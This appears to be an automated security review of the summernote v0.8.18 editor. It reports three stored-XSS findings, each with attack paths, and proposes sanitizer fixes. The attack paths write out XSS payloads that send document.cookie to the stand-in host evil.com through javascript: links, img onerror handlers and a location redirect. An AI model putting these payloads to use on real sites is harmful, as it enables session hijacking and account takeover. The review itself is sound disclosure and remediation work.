# Security Review — summernote v0.8.18

**Date:** 2026-05-07  
**Reviewer:** Automated Security Agent  
**Scope:** Full codebase review for XSS and injection vulnerabilities

---

## Summary

| Severity | Count |
|----------|-------|
| HIGH     | 2     |
| MEDIUM   | 1     |

All findings relate to Cross-Site Scripting (XSS) vectors in the editor's content creation and sanitization pipeline. Since summernote is a rich text editor whose output is typically stored and displayed to other users, these XSS vectors can lead to **Stored XSS** in applications using this library.

---

## Finding 1: Stored XSS via `javascript:` Protocol in Link URLs

**Severity:** HIGH  
**Location:** `src/js/base/module/Editor.js:211-217`  
**Verified:** Yes

### Description

The `createLink` command's protocol validation regex explicitly allows `javascript:` URLs to pass through without sanitization. The regex `/^([A-Za-z][A-Za-z0-9+-.]*\:|#|\/)/.test(linkUrl)` matches any URI scheme including dangerous ones like `javascript:`, `data:`, and `vbscript:`.

When the "Use Protocol" checkbox is checked in the Link Dialog, the regex is used to determine whether to prepend `http://`. Since `javascript:alert(1)` matches the pattern, it passes through unchanged and is set directly as the link's `href` attribute.

### Impact

An attacker with editor access (e.g., a CMS author, forum poster, or comment author) can create links containing `javascript:` URLs. When the resulting HTML is stored and served to other users, any user clicking the link will execute arbitrary JavaScript in their browser session. This enables session hijacking, credential theft, and account takeover.

### Attack Path

1. Attacker opens the summernote Link Dialog (Ctrl+K)
2. Enters `javascript:fetch('https://evil.com/steal?c='+document.cookie)` in the URL field
3. Enters innocuous display text like "Click here for details"
4. Submits the link — the URL passes protocol validation since `javascript:` matches the regex
5. Content is stored server-side (CMS, forum, etc.)
6. Victim views the page and clicks the benign-looking link
7. JavaScript executes in victim's browser context, exfiltrating session data

### Evidence

- `src/js/base/module/Editor.js:215` — Regex allows any protocol scheme
- `src/js/base/module/Editor.js:233` — URL set directly on anchor `href` without sanitization
- `src/js/base/module/LinkDialog.js:143` — `checkProtocol` passed from dialog
- `src/js/base/settings.js:121-122` — `useProtocol: true` default creates false sense of security

### Remediation

Add an explicit blocklist for dangerous URI schemes before setting the href:

```javascript
const dangerousProtocols = /^(javascript|data|vbscript):/i;
if (dangerousProtocols.test(linkUrl)) {
  linkUrl = this.options.defaultProtocol + linkUrl;
}
```

Or better, use an allowlist approach:

```javascript
const safeProtocols = /^(https?|ftp|mailto|tel|#|\/)/i;
if (!safeProtocols.test(linkUrl)) {
  linkUrl = this.options.defaultProtocol + linkUrl;
}
```

---

## Finding 2: XSS via Unsanitized HTML in Link Text

**Severity:** HIGH  
**Location:** `src/js/base/module/Editor.js:222`  
**Verified:** Yes

### Description

When creating a link where the display text differs from the currently selected text, the link text is directly concatenated into an HTML string and parsed by jQuery:

```javascript
const anchor = rng.insertNode($('<A>' + linkText + '</A>')[0]);
```

The `linkText` value comes directly from user input in the Link Dialog's "Text to display" field (`$linkText.val()`). No HTML encoding or sanitization is performed, allowing arbitrary HTML injection including elements with event handlers.

### Impact

An attacker can inject arbitrary HTML (including `<img>`, `<svg>`, or other elements with event handlers) through the link text field. When stored and displayed to other users, the injected HTML executes immediately without requiring user interaction (e.g., `onerror` on a broken image fires automatically).

### Attack Path

1. Attacker opens the Link Dialog
2. In "Text to display" field, enters: `<img src=x onerror="fetch('https://evil.com/'+document.cookie)">`
3. Enters any valid URL
4. Clicks Insert — since the text differs from the selection, `isTextChanged` is true
5. jQuery parses `$('<A><img src=x onerror="..."</A>')`, creating an anchor containing an img element
6. The img element is inserted into the DOM; since `src=x` fails to load, `onerror` fires immediately
7. Content is stored and when displayed to any other user, the XSS payload executes automatically

### Evidence

- `src/js/base/module/Editor.js:222` — Unsanitized HTML concatenation
- `src/js/base/module/LinkDialog.js:141` — Raw `.val()` passed as link text
- `src/js/base/module/LinkDialog.js:138` — linkInfo.text passed directly to createLink

### Remediation

Use `document.createTextNode()` or jQuery's `.text()` method instead of HTML concatenation:

```javascript
if (isTextChanged) {
  rng = rng.deleteContents();
  const anchor = document.createElement('A');
  anchor.textContent = linkText;
  rng.insertNode(anchor);
  anchors.push(anchor);
}
```

---

## Finding 3: Insufficient XSS Sanitization in Codeview HTML Purifier

**Severity:** MEDIUM  
**Location:** `src/js/base/settings.js:237` and `src/js/base/module/Codeview.js:72-95`  
**Verified:** Yes

### Description

The `purify()` function uses a regex-based tag blocklist to sanitize HTML when switching from codeview to WYSIWYG mode. The regex only blocks a specific set of tags:

```
applet, base, bgsound, blink, embed, frame, frameset, ilayer, layer, link, meta, object, script, style, title, textarea, xml
```

This misses numerous XSS vectors:
- Event handler attributes on allowed elements: `<img src=x onerror=alert(1)>`
- SVG-based XSS: `<svg onload=alert(1)>`
- HTML5 element events: `<details ontoggle=alert(1) open>`
- `javascript:` URLs in href/src attributes
- CSS-based attacks via inline `style` attributes

The `purify()` function is also invoked by the `pasteHTML` API method (via `this.context.invoke('codeview.purify', markup)`), meaning programmatically pasted HTML also only receives this weak sanitization.

### Impact

Any HTML content passed through the `purify()` function (codeview-to-WYSIWYG transitions or `pasteHTML` API calls) can contain XSS payloads using event handlers on non-blocklisted elements. Applications relying on summernote's built-in sanitization as their only defense will be vulnerable to stored XSS.

### Attack Path

1. Author switches to codeview mode
2. Enters: `<img src=x onerror="document.location='https://evil.com/?c='+document.cookie">`
3. Switches back to WYSIWYG mode — `purify()` runs but does not strip the `<img>` tag or its `onerror` attribute
4. Content is saved via the application's backend
5. When any user views the content, the image fails to load and `onerror` fires

Alternatively via API:
```javascript
$('#editor').summernote('pasteHTML', '<svg onload="alert(document.domain)">');
```

### Evidence

- `src/js/base/settings.js:237` — Incomplete blocklist regex
- `src/js/base/module/Codeview.js:72-75` — purify implementation
- `src/js/base/module/Editor.js:150` — pasteHTML calls purify

### Remediation

1. Use an attribute-aware HTML sanitizer (e.g., DOMPurify) instead of regex-based tag stripping
2. Strip all event handler attributes (`on*`) from all elements
3. Sanitize URL attributes (`href`, `src`, `action`) to block `javascript:` and `data:` URIs

```javascript
purify(value) {
  if (this.options.codeviewFilter) {
    // Use DOMPurify or equivalent
    if (window.DOMPurify) {
      return DOMPurify.sanitize(value, {
        ALLOWED_URI_REGEXP: /^(?:(?:https?|ftp|mailto|tel):|[^a-z]|[a-z+.-]+(?:[^a-z+.\-:]|$))/i
      });
    }
    // Fallback: strip event handlers
    value = value.replace(/\s+on\w+\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)/gi, '');
    value = value.replace(this.options.codeviewFilterRegex, '');
  }
  return value;
}
```

---

## PoC Video Notes

Proof-of-concept videos were not generated for these findings because:
1. This is a client-side JavaScript library that requires a browser environment with jQuery and DOM APIs
2. The vulnerabilities are in content creation/sanitization logic that can be verified through code tracing
3. The attack chains are well-documented and follow standard XSS exploitation patterns
